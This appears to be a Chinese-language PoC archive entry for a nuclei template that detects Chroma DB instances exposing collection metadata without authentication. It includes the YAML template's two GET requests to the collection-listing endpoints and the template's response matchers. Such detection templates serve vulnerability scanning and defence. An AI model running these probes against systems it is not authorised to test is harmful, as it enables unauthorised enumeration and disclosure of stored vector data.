---
title: 'chroma-db-unauth: Chroma DB - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Chroma DB
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/chroma-db-unauth.yaml
biupoc_url: https://poc.biu.life/ti/bNd5Uk6E1uRKIHELONvA5ej24qLZ69L1Du82BXTEJDN_IxdoVc0L2KhHyAcy45Jz7YspE9tuEgAm6qxvP51HPoT4G7hhtlav7w
references:
- https://pentest-tools.com/vulnerabilities-exploits/chroma-db-information-disclosure_28694
- https://s4e.io/tools/chroma-db-information-disclosure-detection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/d5524e044ee486c974522ef7833b4faf9ed13ee1
- https://www.upguard.com/blog/open-chroma-databases-ai-attack-surface
- https://www.trendmicro.com/vinfo/us/security/news/threat-landscape/trend-micro-state-of-ai-security-report-1h-2025
- https://www.wordfence.com/blog/2026/03/wordfence-intelligence-weekly-wordpress-vulnerability-report-march-2-2026-to-march-8-2026/
---

# chroma-db-unauth: Chroma DB - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bNd5Uk6E1uRKIHELONvA5ej24qLZ69L1Du82BXTEJDN_IxdoVc0L2KhHyAcy45Jz7YspE9tuEgAm6qxvP51HPoT4G7hhtlav7w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Chroma DB
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Chroma DB API endpoints were accessible and exposed collection metadata, enabling enumeration of collections under the default tenant and database, potentially leading to sensitive vector data disclosure.

## PoC

```yaml
id: chroma-db-unauth

info:
  name: Chroma DB - Information Disclosure
  author: Shay Ben Tikva
  severity: high
  description: |
    Chroma DB API endpoints were accessible and exposed collection metadata, enabling enumeration of collections under the default tenant and database, potentially leading to sensitive vector data disclosure.
  reference:
    - https://www.trychroma.com/security
    - https://github.com/shaybentk/chroma-db-unauthorized-info-disclosure
  metadata:
    max-request: 2
    verified: true
  tags: misconfig,api,info-leak,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/collections?tenant=default_tenant&database=default_database"
      - "{{BaseURL}}/api/v2/tenants/default_tenant/databases/default_database/collections"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"sync_threshold":'
          - '"log_position"'
        condition: and

      - type: word
        part: content_type
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ef555aaaf727ca93029818a82ffca72eff257f485fcb2d16f6108242ce6d5b1102201b2ce158a585ae2006f3071512f78608675a5d0943d3994880a6dc20e098dad9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_chroma-db-unauth-chroma-db-information-disclosure.yaml`](../../pocs/2026/2026_chroma-db-unauth-chroma-db-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/chroma-db-unauth.yaml
- https://pentest-tools.com/vulnerabilities-exploits/chroma-db-information-disclosure_28694
- https://s4e.io/tools/chroma-db-information-disclosure-detection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/d5524e044ee486c974522ef7833b4faf9ed13ee1
- https://www.upguard.com/blog/open-chroma-databases-ai-attack-surface
- https://www.trendmicro.com/vinfo/us/security/news/threat-landscape/trend-micro-state-of-ai-security-report-1h-2025
- https://www.wordfence.com/blog/2026/03/wordfence-intelligence-weekly-wordpress-vulnerability-report-march-2-2026-to-march-8-2026/
